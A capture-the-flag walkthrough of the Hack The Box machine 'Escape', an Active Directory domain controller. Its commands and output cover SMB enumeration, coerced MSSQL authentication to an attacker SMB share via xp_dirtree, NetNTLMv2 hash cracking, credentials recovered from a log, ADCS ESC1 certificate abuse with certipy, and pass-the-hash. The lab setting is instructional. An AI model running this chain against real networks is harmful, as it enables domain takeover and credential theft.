# HTB: Escape

![Escape Logo](image.png)

| Field | Details |
| - | - |
| Platform | [Hack The Box](https://app.hackthebox.com/machines/Escape) |
| Difficulty | Medium |
| OS | Windows |
| Author | ByteFragment |
| Date | December 2nd 2026 |


## Enumeration.

### NMAP

Let's start off by port scanning the target using nmap via the command:

```
sudo nmap -sC -sV -T4 -p- 10.129.228.253 -oN nmap
```

This gives us the open TCP ports running on the target machine as well as the services running on those ports. The `-oN nmap` flag and argument means that the output will also be written to a file titled `nmap` so we can reference it later if needed without running a whole new scan:

```
PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-12-03 05:19:06Z)
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: sequel.htb, Site: Default-First-Site-Name)
|_ssl-date: 2026-12-03T05:20:17+00:00; +8h00m00s from scanner time.
| ssl-cert: Subject: 
| Subject Alternative Name: DNS:dc.sequel.htb, DNS:sequel.htb, DNS:sequel
| Not valid before: 2024-01-18T23:03:57
|_Not valid after:  2074-01-05T23:03:57
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: sequel.htb, Site: Default-First-Site-Name)
| ssl-cert: Subject: 
| Subject Alternative Name: DNS:dc.sequel.htb, DNS:sequel.htb, DNS:sequel
| Not valid before: 2024-01-18T23:03:57
|_Not valid after:  2074-01-05T23:03:57
|_ssl-date: 2026-12-03T05:20:17+00:00; +8h00m01s from scanner time.
1433/tcp  open  ms-sql-s      Microsoft SQL Server 2019 15.00.2000.00; RTM
| ms-sql-info: 
|   10.129.228.253:1433: 
|     Version: 
|       name: Microsoft SQL Server 2019 RTM
|       number: 15.00.2000.00
|       Product: Microsoft SQL Server 2019
|       Service pack level: RTM
|       Post-SP patches applied: false
|_    TCP port: 1433
|_ssl-date: 2026-12-03T05:20:17+00:00; +8h00m00s from scanner time.
| ms-sql-ntlm-info: 
|   10.129.228.253:1433: 
|     Target_Name: sequel
|     NetBIOS_Domain_Name: sequel
|     NetBIOS_Computer_Name: DC
|     DNS_Domain_Name: sequel.htb
|     DNS_Computer_Name: dc.sequel.htb
|     DNS_Tree_Name: sequel.htb
|_    Product_Version: 10.0.17763
| ssl-cert: Subject: commonName=SSL_Self_Signed_Fallback
| Not valid before: 2026-12-03T05:15:49
|_Not valid after:  2056-12-03T05:15:49
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: sequel.htb, Site: Default-First-Site-Name)
|_ssl-date: 2026-12-03T05:20:17+00:00; +8h00m00s from scanner time.
| ssl-cert: Subject: 
| Subject Alternative Name: DNS:dc.sequel.htb, DNS:sequel.htb, DNS:sequel
| Not valid before: 2024-01-18T23:03:57
|_Not valid after:  2074-01-05T23:03:57
3269/tcp  open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: sequel.htb, Site: Default-First-Site-Name)
|_ssl-date: 2026-12-03T05:20:17+00:00; +8h00m01s from scanner time.
| ssl-cert: Subject: 
| Subject Alternative Name: DNS:dc.sequel.htb, DNS:sequel.htb, DNS:sequel
| Not valid before: 2024-01-18T23:03:57
|_Not valid after:  2074-01-05T23:03:57
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
9389/tcp  open  mc-nmf        .NET Message Framing
49667/tcp open  msrpc         Microsoft Windows RPC
49689/tcp open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
49690/tcp open  msrpc         Microsoft Windows RPC
49706/tcp open  msrpc         Microsoft Windows RPC
49716/tcp open  msrpc         Microsoft Windows RPC
Service Info: Host: DC; OS: Windows; CPE: cpe:/o:microsoft:windows
```

From the nmap results, we can see that the target machine is running a `DNS` server on port 53, `LDAP` on port 389, `kerberos` on port 88, `SMB` share on port 445, `MSSQL` on port 1433, and `windows remote management` on port 5985. We can also see that the Host is named  `DC` and the domain is `sequel.htb` so lets add `dc.sequel.htb` and `sequel.htb` to our /etc/hosts file.

### SMB Service Enumeration

Let's begin by enumerating the SMB service running on port 445 using [NetExec](https://www.kali.org/tools/netexec/).

Since we did not start with any provided credentials let's see if we have access to the service as a `guest` account:

```
┌──(kali㉿kali)-[~/labs_htb/Escape]
└─$ nxc smb sequel.htb -u 'guest' -p ''
SMB         10.129.228.253  445    DC               [*] Windows 10 / Server 2019 Build 17763 x64 (name:DC) (domain:sequel.htb) (signing:True) (SMBv1:None) (Null Auth:True)                                                                                                                       
SMB         10.129.228.253  445    DC               [+] sequel.htb\guest:######## 
```

Great! Now lets add the `--shares` option to see what shares the guest user has access to:

```
┌──(kali㉿kali)-[~/labs_htb/Escape]
└─$ nxc smb sequel.htb -u 'guest' -p '' --shares
SMB         10.129.228.253  445    DC               [*] Windows 10 / Server 2019 Build 17763 x64 (name:DC) (domain:sequel.htb) (signing:True) (SMBv1:None) (Null Auth:True)                                                                                                                       
SMB         10.129.228.253  445    DC               [+] sequel.htb\guest:######## 
SMB         10.129.228.253  445    DC               [*] Enumerated shares
SMB         10.129.228.253  445    DC               Share           Permissions     Remark
SMB         10.129.228.253  445    DC               -----           -----------     ------
SMB         10.129.228.253  445    DC               ADMIN$                          Remote Admin
SMB         10.129.228.253  445    DC               C$                              Default share
SMB         10.129.228.253  445    DC               IPC$            READ            Remote IPC
SMB         10.129.228.253  445    DC               NETLOGON                        Logon server share 
SMB         10.129.228.253  445    DC               Public          READ            
SMB         10.129.228.253  445    DC               SYSVOL                          Logon server share 
```

It' looks like we have `READ` permissions on the `$IPC` and `Public` shares, lets use the NetExec Spider module to see what the shares contain:

```
┌──(kali㉿kali)-[~/labs_htb/Escape]
└─$ nxc smb sequel.htb -u 'guest' -p '' -M spider_plus               
SMB         10.129.228.253  445    DC               [*] Windows 10 / Server 2019 Build 17763 x64 (name:DC) (domain:sequel.htb) (signing:True) (SMBv1:None) (Null Auth:True)                                                                                                                       
SMB         10.129.228.253  445    DC               [+] sequel.htb\guest:######## 
SPIDER_PLUS 10.129.228.253  445    DC               [*] Started module spidering_plus with the following options:
SPIDER_PLUS 10.129.228.253  445    DC               [*]  DOWNLOAD_FLAG: False
SPIDER_PLUS 10.129.228.253  445    DC               [*]     STATS_FLAG: True
SPIDER_PLUS 10.129.228.253  445    DC               [*] EXCLUDE_FILTER: ['print$', 'ipc$']
SPIDER_PLUS 10.129.228.253  445    DC               [*]   EXCLUDE_EXTS: ['ico', 'lnk']
SPIDER_PLUS 10.129.228.253  445    DC               [*]  MAX_FILE_SIZE: 50 KB
SPIDER_PLUS 10.129.228.253  445    DC               [*]  OUTPUT_FOLDER: /home/kali/.nxc/modules/nxc_spider_plus
SMB         10.129.228.253  445    DC               [*] Enumerated shares
SMB         10.129.228.253  445    DC               Share           Permissions     Remark
SMB         10.129.228.253  445    DC               -----           -----------     ------
SMB         10.129.228.253  445    DC               ADMIN$                          Remote Admin
SMB         10.129.228.253  445    DC               C$                              Default share
SMB         10.129.228.253  445    DC               IPC$            READ            Remote IPC
SMB         10.129.228.253  445    DC               NETLOGON                        Logon server share 
SMB         10.129.228.253  445    DC               Public          READ            
SMB         10.129.228.253  445    DC               SYSVOL                          Logon server share 
SPIDER_PLUS 10.129.228.253  445    DC               [+] Saved share-file metadata to "/home/kali/.nxc/modules/nxc_spider_plus/10.129.228.253.json
```

This command enumerates the SMB server and saves metadata about the found files to a .json file:

```
┌──(kali㉿kali)-[~/labs_htb/Escape]
└─$ cat /home/kali/.nxc/modules/nxc_spider_plus/10.129.228.253.json | jq  
{
  "Public": {
    "SQL Server Procedures.pdf": {
      "atime_epoch": "2022-11-19 03:50:54",
      "ctime_epoch": "2022-11-17 11:47:32",
      "mtime_epoch": "2022-11-19 03:51:25",
      "size": "48.39 KB"
    }
  }
}
```

Here we see that the `Public` share contains a single PDF file, `"SQL Server Procedures.pdf"`. Lets download it and see what it contains:

```
┌──(kali㉿kali)-[~/labs_htb/Escape]
└─$ nxc smb sequel.htb -u 'guest' -p '' --share Public --get-file "SQL Server Procedures.pdf" "SQL Server Procedures.pdf" 
SMB         10.129.228.253  445    DC               [*] Windows 10 / Server 2019 Build 17763 x64 (name:DC) (domain:sequel.htb) (signing:True) (SMBv1:None) (Null Auth:True)                                                                                                                       
SMB         10.129.228.253  445    DC               [+] sequel.htb\guest:######## 
SMB         10.129.228.253  445    DC               [*] Copying "SQL Server Procedures.pdf" to "SQL Server Procedures.pdf"
SMB         10.129.228.253  445    DC               [+] File "SQL Server Procedures.pdf" was downloaded to "SQL Server Procedures.pdf"
```

Opening the PDF we see it contains a guide on connecting to the SQL Server starting with a very interesting paragraph:

```
Since last year we've got quite few accidents with our SQL Servers (looking at you Ryan, with your instance on the DC, why should
you even put a mock instance on the DC?!). So Tom decided it was a good idea to write a basic procedure on how to access and
then test any changes to the database. Of course none of this will be done on the live server, we cloned the DC mockup to a
dedicated server.
Tom will remove the instance from the DC as soon as he comes back from his vacation.
The second reason behind this document is to work like a guide when no senior can be available for all juniors
```

It references a SQL Server instance being ran on the Domain Controller that will be removed by Tom `"as he comes back from his vacation"` so we can assume it is still there.

At the bottom of the document we find a set of credentials for new hires:

```
Bonus

For new hired and those that are still waiting their users to be created and perms assigned, can sneak a peek at the Database with
user PublicUser and password <REDACTED> .
Refer to the previous guidelines and make sure to switch the "Windows Authentication" to "SQL Server Authentication".
```

Before we move on to enumerating the SQL Server lets see if we can use NetExec to get a list of usernames using the `--rid-brute` option:

```
┌──(kali㉿kali)-[~/labs_htb/Escape]
└─$ nxc smb sequel.htb -u 'guest' -p '' --rid-brute
SMB         10.129.228.253  445    DC               [*] Windows 10 / Server 2019 Build 17763 x64 (name:DC) (domain:sequel.htb) (signing:True) (SMBv1:None) (Null Auth:True)                                                                                                                       
SMB         10.129.228.253  445    DC               [+] sequel.htb\guest:######## 
SMB         10.129.228.253  445    DC               498: sequel\Enterprise Read-only Domain Controllers (SidTypeGroup)
SMB         10.129.228.253  445    DC               500: sequel\Administrator (SidTypeUser)
SMB         10.129.228.253  445    DC               501: sequel\Guest (SidTypeUser)
SMB         10.129.228.253  445    DC               502: sequel\krbtgt (SidTypeUser)
SMB         10.129.228.253  445    DC               512: sequel\Domain Admins (SidTypeGroup)
SMB         10.129.228.253  445    DC               513: sequel\Domain Users (SidTypeGroup)
SMB         10.129.228.253  445    DC               514: sequel\Domain Guests (SidTypeGroup)
SMB         10.129.228.253  445    DC               515: sequel\Domain Computers (SidTypeGroup)
SMB         10.129.228.253  445    DC               516: sequel\Domain Controllers (SidTypeGroup)
SMB         10.129.228.253  445    DC               517: sequel\Cert Publishers (SidTypeAlias)
SMB         10.129.228.253  445    DC               518: sequel\Schema Admins (SidTypeGroup)
SMB         10.129.228.253  445    DC               519: sequel\Enterprise Admins (SidTypeGroup)
SMB         10.129.228.253  445    DC               520: sequel\Group Policy Creator Owners (SidTypeGroup)
SMB         10.129.228.253  445    DC               521: sequel\Read-only Domain Controllers (SidTypeGroup)
SMB         10.129.228.253  445    DC               522: sequel\Cloneable Domain Controllers (SidTypeGroup)
SMB         10.129.228.253  445    DC               525: sequel\Protected Users (SidTypeGroup)
SMB         10.129.228.253  445    DC               526: sequel\Key Admins (SidTypeGroup)
SMB         10.129.228.253  445    DC               527: sequel\Enterprise Key Admins (SidTypeGroup)
SMB         10.129.228.253  445    DC               553: sequel\RAS and IAS Servers (SidTypeAlias)
SMB         10.129.228.253  445    DC               571: sequel\Allowed RODC Password Replication Group (SidTypeAlias)
SMB         10.129.228.253  445    DC               572: sequel\Denied RODC Password Replication Group (SidTypeAlias)
SMB         10.129.228.253  445    DC               1000: sequel\DC$ (SidTypeUser)
SMB         10.129.228.253  445    DC               1101: sequel\DnsAdmins (SidTypeAlias)
SMB         10.129.228.253  445    DC               1102: sequel\DnsUpdateProxy (SidTypeGroup)
SMB         10.129.228.253  445    DC               1103: sequel\Tom.Henn (SidTypeUser)
SMB         10.129.228.253  445    DC               1104: sequel\Brandon.Brown (SidTypeUser)
SMB         10.129.228.253  445    DC               1105: sequel\Ryan.Cooper (SidTypeUser)
SMB         10.129.228.253  445    DC               1106: sequel\sql_svc (SidTypeUser)
SMB         10.129.228.253  445    DC               1107: sequel\James.Roberts (SidTypeUser)
SMB         10.129.228.253  445    DC               1108: sequel\Nicole.Thompson (SidTypeUser)
SMB         10.129.228.253  445    DC               1109: sequel\SQLServer2005SQLBrowserUser$DC (SidTypeAlias)
```

Great! However in this format it is not much use to us so lets re-run the command again but this time appending `> rid_enum.txt` to the end of the command to pipe the results into a file. Once this is done we can use `grep` to pull out all the usernames:

```
┌──(kali㉿kali)-[~/labs_htb/Escape]
└─$  grep -E 'SidTypeUser|\[\+\]' rid_enum.txt | grep -oP '(?<=\\)[^\s:(]+'                
guest
Administrator
Guest
krbtgt
DC$
Tom.Henn
Brandon.Brown
Ryan.Cooper
sql_svc
James.Roberts
Nicole.Thompson
```

Let's add those to the usernames.txt file!

## FootHold

Let's connect to the MSSQL server using `impacket-mssql`:

```
┌──(kali㉿kali)-[~/labs_htb/Escape]
└─$ impacket-mssqlclient PublicUser:<REDACTED@dc.sequel.htb
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies 

[*] Encryption required, switching to TLS
[*] ENVCHANGE(DATABASE): Old Value: master, New Value: master
[*] ENVCHANGE(LANGUAGE): Old Value: , New Value: us_english
[*] ENVCHANGE(PACKETSIZE): Old Value: 4096, New Value: 16192
[*] INFO(DC\SQLMOCK): Line 1: Changed database context to 'master'.
[*] INFO(DC\SQLMOCK): Line 1: Changed language setting to us_english.
[*] ACK: Result: 1 - Microsoft SQL Server 2019 RTM (15.0.2000)
[!] Press help for extra shell commands
SQL (PublicUser  guest@master)>
```

Enumerating the service we find that as the database itself doesn't contain anything of not but this does not mean we cannot exploit our access. [hackviser](https://hackviser.com/tactics/pentesting/services/mssql) has a great page on enumerating and exploiting MSSQL servers. We will focus on the section `Capturing MSSQL Service Hash` which is listed below:

```
# Force MSSQL to authenticate to attacker's SMB share
# Start Responder on attacker machine
sudo responder -I eth0

# On MSSQL
EXEC xp_dirtree '\\attacker-ip\share';
```

After following the steps above we find that our responder has captured the hash for the `sql_svc` user :

![sql_svc Hash](image-1.png)

We can now attempt to crack this hash using hashcat. The hashcat mode for `NetNTLMv2` is `5600` and we will be using the `rockyou.txt` wordlist thus or final command looks like this:

```
──(kali㉿kali)-[~/labs_htb/Escape]
└─$ hashcat -m 5600 sql_svc.hash /usr/share/wordlists/rockyou.txt 
hashcat (v8.0.0) starting

OpenCL API (OpenCL 3.0 ) - Platform #1 [Mesa/X.org]
===================================================
* Device #01: llvmpipe (LLVM 21.1.8, 256 bits), 3939/7942 MB (1023 MB allocatable), 8MCU

--- SNIP ---
```

The time it takes to crack the hash will depend on the specifics of your machine but after a few minutes we find that the hash was cracked!

```
--- SNIP ---

Session..........: hashcat
Status...........: Cracked
Hash.Mode........: 5600 (NetNTLMv2)
Hash.Target......: SQL_SVC::sequel:<REDACTED>

--- SNIP ---
```

Looking back at our nmap scan we see that there is a `Windows Remote Management` server running on the target machine. Let's see if we can use these sql_svc credentials to gain access to the system:

```
┌──(kali㉿kali)-[~/labs_htb/Escape]
└─$ evil-winrm -i dc.sequel.htb -u sql_svc -p '<REDACTED>'
                                        
Evil-WinRM shell v4.1
                                        
Info: Establishing connection to remote endpoint
                                        
Info: Connection successful
*Evil-WinRM* PS C:\Users\sql_svc\Documents> whoami
sequel\sql_svc
*Evil-WinRM* PS C:\Users\sql_svc\Documents> hostname
dc
*Evil-WinRM* PS C:\Users\sql_svc\Documents>
```

Success! We know have a foothold on the target system however the user.txt flag is not in the sql_svc users Desktop directory meaning we need to gain access to another user.

## Lateral Movement

Listing the contents of the `C:\Users` directory we find that the name of the other user is `Ryan.Cooper`. Remembering back to the PDF document we obtained Ryan is the user who set up the SQL Server instance so maybe there is something useful in the `C:/SQLServer` directory:

```
*Evil-WinRM* PS C:\> dir "C:/SQLServer/"


    Directory: C:\SQLServer


Mode                LastWriteTime         Length Name
----                -------------         ------ ----
d-----         2/7/2023   8:06 AM                Logs
d-----       11/18/2022   1:37 PM                SQLEXPR_2019
-a----       11/18/2022   1:35 PM        6379936 sqlexpress.exe
-a----       11/18/2022   1:36 PM      268090448 SQLEXPR_x64_ENU.exe


*Evil-WinRM* PS C:\> dir "C:/SQLServer/Logs/"


    Directory: C:\SQLServer\Logs


Mode                LastWriteTime         Length Name
----                -------------         ------ ----
-a----         2/7/2023   8:06 AM          27608 ERRORLOG.BAK
```

In the `C:/SQLServer/Logs/` directory there is a single `ERRORLOG.BAK` file that contains a set of credentials:

```
--- SNIP ---

2022-11-18 13:43:07.44 Logon       Logon failed for user 'sequel.htb\Ryan.Cooper'. Reason: Password did not match that for the login provided. [CLIENT: 127.0.0.1]
2022-11-18 13:43:07.48 Logon       Error: 18456, Severity: 14, State: 8.
2022-11-18 13:43:07.48 Logon       Logon failed for user '<REDACTED>'. Reason: Password did not match that for the login provided. [CLIENT: 127.0.0.1]
2022-11-18 13:43:07.72 spid51      Attempting to load library 'xpstar.dll' into memory. This is an informational message only. No user action is required.

--- SNIP ---
```

Using NetExec we can validate these credentials:

```
┌──(kali㉿kali)-[~/labs_htb/Escape]
└─$ nxc smb 10.129.228.253 -u ryan.cooper -p <REDACTED>         
SMB         10.129.228.253  445    DC               [*] Windows 10 / Server 2019 Build 17763 x64 (name:DC) (domain:sequel.htb) (signing:True) (SMBv1:None) (Null Auth:True)                                                                                                                       
SMB         10.129.228.253  445    DC               [+] sequel.htb\ryan.cooper:######## 
```

Great! Now let's again use evil-winrm to access the target machine:

```
┌──(kali㉿kali)-[~/labs_htb/Escape]
└─$ evil-winrm -i dc.sequel.htb -u ryan.cooper -p NuclearMosquito3  
                                        
Evil-WinRM shell v4.1
                                        
Info: Establishing connection to remote endpoint
                                        
Info: Connection successful
*Evil-WinRM* PS C:\Users\Ryan.Cooper\Documents> whoami
sequel\ryan.cooper
*Evil-WinRM* PS C:\Users\Ryan.Cooper\Documents> hostname
dc
*Evil-WinRM* PS C:\Users\Ryan.Cooper\Documents> 
```

The user.txt flag can be found in Ryan.Cooper's Desktop folder.

## Privilege Escalation

Before we begin trying to escalate our privileges we should use our Ryan.Cooper credentials to run `bloodhound-python` and get a better understanding of the internal layout of the target system.

Before running the bloodhound-python command we need to sync our clock with that of the target machine or else we will get an `WARNING: Failed to get Kerberos TGT. Falling back to NTLM authentication. Error: Kerberos SessionError: KRB_AP_ERR_SKEW(Clock skew too great)` error. We can do this my running the command:

```
┌──(kali㉿kali)-[~/labs_htb/Escape/bloodhound]
└─$ sudo rdate -n 10.129.228.253                         
[sudo] password for kali: 
Thu Dec  3 01:03:51 PST 2026
```

Then we are all set to run the bloodhound-python command:

```
┌──(kali㉿kali)-[~/labs_htb/Escape/bloodhound]
└─$ bloodhound-python -c All -d sequel.htb -u Ryan.Cooper -p  '<REDACTED>' -dc dc.sequel.htb -ns 10.129.228.253
INFO: BloodHound.py for BloodHound LEGACY (BloodHound 4.2 and 4.3)
INFO: Found AD domain: sequel.htb
INFO: Getting TGT for user
INFO: Connecting to LDAP server: dc.sequel.htb
INFO: Testing resolved hostname connectivity dead:beef::5573:69f4:55a2:2390
INFO: Trying LDAP connection to dead:beef::5573:69f4:55a2:2390
WARNING: LDAP Authentication is refused because LDAP signing is enabled. Trying to connect over LDAPS instead...
INFO: Found 1 domains
INFO: Found 1 domains in the forest
INFO: Found 1 computers
INFO: Connecting to LDAP server: dc.sequel.htb
INFO: Testing resolved hostname connectivity dead:beef::5573:69f4:55a2:2390
INFO: Trying LDAP connection to dead:beef::5573:69f4:55a2:2390
WARNING: LDAP Authentication is refused because LDAP signing is enabled. Trying to connect over LDAPS instead...
INFO: Found 10 users
INFO: Found 53 groups
INFO: Found 2 gpos
INFO: Found 1 ous
INFO: Found 19 containers
INFO: Found 0 trusts
INFO: Starting computer enumeration with 10 workers
INFO: Querying computer: dc.sequel.htb
INFO: Done in 00M 21S
```

This gives us a series of .json files that we need to upload to BloodHound:

```
┌──(kali㉿kali)-[~/labs_htb/Escape/bloodhound]
└─$ ls
20261203010406_computers.json   20261203010406_domains.json  20261203010406_groups.json  20261203010406_users.json
20261203010406_containers.json  20261203010406_gpos.json     20261203010406_ous.json
```

We can start BloodHound using the `bloodhound-start` command, then once it has launched we can select the `Quick Upload` from the left side menu and upload our .json files:

![BloodHound File Upload](image-2.png)

Once the upload has finished processing lets search for `ryan.cooper` and mark the user object as owned:

![ryan.cooper owned](image-3.png)

Running the `Shortest Path from Owned` Cypher Query we don't find anything particularly interesting.

However if we run the `Locations of Tier Zero / High Value objects` query we see that there is a `CERT PUBLISHERS` AD Group.

Let's use the [certipy-ad](https://www.kali.org/tools/certipy-ad/) tool to look for any vulnerable certificate templates:

```
┌──(kali㉿kali)-[~/labs_htb/Escape]
└─$ certipy-ad find -u ryan.cooper@10.129.228.253 -p '<REDACTED>' -dc-ip 10.129.228.253 -vulnerable
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Finding certificate templates
[*] Found 34 certificate templates
[*] Finding certificate authorities
[*] Found 1 certificate authority
[*] Found 12 enabled certificate templates
[*] Finding issuance policies
[*] Found 15 issuance policies
[*] Found 0 OIDs linked to templates
[*] Retrieving CA configuration for 'sequel-DC-CA' via RRP
[*] Successfully retrieved CA configuration for 'sequel-DC-CA'
[*] Checking web enrollment for CA 'sequel-DC-CA' @ 'dc.sequel.htb'
[!] Error checking web enrollment: timed out
[!] Use -debug to print a stacktrace
[!] Error checking web enrollment: timed out
[!] Use -debug to print a stacktrace
[*] Saving text output to '20261203015857_Certipy.txt'
[*] Wrote text output to '20261203015857_Certipy.txt'
[*] Saving JSON output to '20261203015857_Certipy.json'
[*] Wrote JSON output to '20261203015857_Certipy.json'
```

The results are saved as both a .txt file and a .json file. We can view the json file contents by cat-ing the file and piping the output into `jq` a command line json parser:

```
┌──(kali㉿kali)-[~/labs_htb/Escape]
└─$ cat 20261203015857_Certipy.json | jq

--- SNIP ---

 "Certificate Templates": {
    "0": {
      "Template Name": "UserAuthentication",
      "Display Name": "UserAuthentication",
      "Certificate Authorities": [
        "sequel-DC-CA"
      ],
      "Enabled": true,
      "Client Authentication": true,
      "Enrollment Agent": false,
      "Any Purpose": false,
      "Enrollee Supplies Subject": true,
      "Certificate Name Flag": [
        1
      ],
     
--- SNIP ---

      "[!] Vulnerabilities": {
        "ESC1": "Enrollee supplies subject and template allows client authentication."
      }
    }
  }
```

From this we can see that the `UserAuthentication` template has a `"ESC1": "Enrollee supplies subject and template allows client authentication."` vulnerability.

We can reference the [certipy wiki](https://github.com/ly4k/Certipy/wiki/06-‐-Privilege-Escalation#esc1-enrollee-supplied-subject-for-client-authentication) for exploitation steps for the ESC1 vulnerability.

The first step in this process is to retrieve the administrators SID using the command:

```
┌──(kali㉿kali)-[~/labs_htb/Escape]
└─$ certipy-ad account -u ryan.cooper@10.129.228.253 -p '<REDACTED>' -dc-ip 10.129.228.253 -user 'administrator' read
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Reading attributes for 'Administrator':
    cn                                  : Administrator
    distinguishedName                   : CN=Administrator,CN=Users,DC=sequel,DC=htb
    name                                : Administrator
    objectSid                           : S-1-5-21-4078382237-1492182817-2568127209-500
    sAMAccountName                      : Administrator
    userAccountControl                  : 1114624
    whenCreated                         : 2022-11-18T17:11:51+00:00
    whenChanged                         : 2026-12-03T05:16:01+00:00
```

We can now request a certificate for the administrator user:

```
┌──(kali㉿kali)-[~/labs_htb/Escape]
└─$ certipy-ad req -ca sequel-DC-CA -u ryan.cooper -p '<REDACTED>' -dc-ip 10.129.228.253 -target dc.sequel.htb -template UserAuthentication -upn administrator@sequel.htb -sid 'S-1-5-21-4078382237-1492182817-2568127209-500' -debug
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[+] Nameserver: '10.129.228.253'
[+] DC IP: '10.129.228.253'
[+] DC Host: None
[+] Target IP: None
[+] Remote Name: 'dc.sequel.htb'
[+] Domain: ''
[+] Username: 'RYAN.COOPER'
[+] Trying to resolve 'dc.sequel.htb' at '10.129.228.253'
[+] Generating RSA key
[*] Requesting certificate via RPC
[+] Trying to connect to endpoint: ncacn_np:10.129.228.253[\pipe\cert]
[+] Connected to endpoint: ncacn_np:10.129.228.253[\pipe\cert]
[*] Request ID is 13
[*] Successfully requested certificate
[*] Got certificate with UPN 'administrator@sequel.htb'
[+] Found SID in SAN URL: 'S-1-5-21-4078382237-1492182817-2568127209-500'
[*] Certificate object SID is 'S-1-5-21-4078382237-1492182817-2568127209-500'
[*] Saving certificate and private key to 'administrator.pfx'
[+] Attempting to write data to 'administrator.pfx'
[+] Data written to 'administrator.pfx'
[*] Wrote certificate and private key to 'administrator.pfx'
```

The certificate and private key are written to a file called `administrator.pfx` which we can use to authenticate to the Domain Controller and obtain the Administrator's hash:

```
┌──(kali㉿kali)-[~/labs_htb/Escape]
└─$ certipy-ad auth -pfx ./administrator.pfx -dc-ip 10.129.228.253                                                         
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Certificate identities:
[*]     SAN UPN: 'administrator@sequel.htb'
[*]     SAN URL SID: 'S-1-5-21-4078382237-1492182817-2568127209-500'
[*] Using principal: 'administrator@sequel.htb'
[*] Trying to get TGT...
[*] Got TGT
[*] Saving credential cache to 'administrator.ccache'
[*] Wrote credential cache to 'administrator.ccache'
[*] Trying to retrieve NT hash for 'administrator'
[*] Got hash for 'administrator@sequel.htb': aad3b435b51404eeaad3b435b51404ee:<REDACTED>
```

Great! With the admin hash obtained we can use it to log into the target machine using `evil-winrm`:

```
┌──(kali㉿kali)-[~/labs_htb/Escape]
└─$ evil-winrm -i dc.sequel.htb -u administrator -H <REDACTED>
                                        
Evil-WinRM shell v4.1
                                        
Info: Establishing connection to remote endpoint
                                        
Info: Connection successful
*Evil-WinRM* PS C:\Users\Administrator\Documents> whoami
sequel\administrator
*Evil-WinRM* PS C:\Users\Administrator\Documents> hostname
dc
```

The root.txt hash can be found in the Administrator's Desktop directory thus solving the challenge!

![Challenge Solved](image-4.png)

